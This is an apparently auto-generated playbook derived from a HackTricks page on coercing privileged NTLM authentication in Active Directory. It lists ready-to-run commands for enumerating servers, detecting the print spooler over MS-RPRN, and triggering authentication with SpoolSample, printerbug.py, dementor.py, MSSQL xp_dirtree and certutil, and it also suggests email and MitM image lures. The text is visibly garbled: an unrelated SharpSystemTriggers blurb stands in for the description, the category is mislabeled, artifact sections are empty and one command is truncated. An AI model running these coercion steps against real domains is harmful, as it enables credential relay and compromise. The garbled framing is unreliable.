# Force NTLM Privileged Authentication

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2324B9A173AB4D1C`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

SharpSystemTriggers is a collection of remote authentication triggers coded in C# using MIDL compiler for avoiding 3rd party dependencies.

## Concept

SharpSystemTriggers is a collection of remote authentication triggers coded in C# using MIDL compiler for avoiding 3rd party dependencies.

## Objective

Reproduce the documented solution for Force NTLM Privileged Authentication and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding Windows Servers on the domain
- Finding Spooler services listening
- Finding Spooler services listening (command 2)
- Ask the service to authenticate against an arbitrary host

## Tools

python, file, responder

## Phases

### analysis: Finding Windows Servers on the domain

Using PowerShell, get a list of Windows boxes. Servers are usually priority, so lets focus there:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*windows*server*") -and (OperatingSystem -notlike "2016") -and (Enabled -eq "True")} -Properties * | select Name | ft -HideTableHeaders > servers.txt
```

### analysis: Finding Spooler services listening

Using a slightly modified @mysmartlogin's (Vincent Le Toux's) SpoolerScanner, see if the Spooler Service is listening: You can also use rpcdump.py on Linux and look for the MS-RPRN Protocol

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

### analysis: Finding Spooler services listening (command 2)

Using a slightly modified @mysmartlogin's (Vincent Le Toux's) SpoolerScanner, see if the Spooler Service is listening: You can also use rpcdump.py on Linux and look for the MS-RPRN Protocol

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

### analysis: Ask the service to authenticate against an arbitrary host

You can compile SpoolSample from here. or use 3xocyte's dementor.py or printerbug.py if you're on Linux

```bash
SpoolSample.exe
```

### analysis: Ask the service to authenticate against an arbitrary host (command 2)

You can compile SpoolSample from here. or use 3xocyte's dementor.py or printerbug.py if you're on Linux

```bash
python dementor.py -d domain -u username -p password  
printerbug.py 'domain/username:password'@
```

### analysis: MSSQL

Or use this other technique: https://github.com/p0dalirius/MSSQL-Analysis-Coerce

Documented artifact:
EXEC xp_dirtree '\\{target_ip}\pwn', 1, 1

### analysis: Certutil

It's possible to use certutil.exe lolbin (Microsoft-signed binary) to coerce NTLM authentication:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

### analysis: Via email

If you know the email address of the user that logs inside a machine you want to compromise, you could just send him an email with a 1x1 image such as and when he opens it, he will try to authenticate.

Documented artifact:

### analysis: MitM

If you can perform a MitM attack to a computer and inject HTML in a page he will visualize you could try injecting an image like the following in the page:

Documented artifact:

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
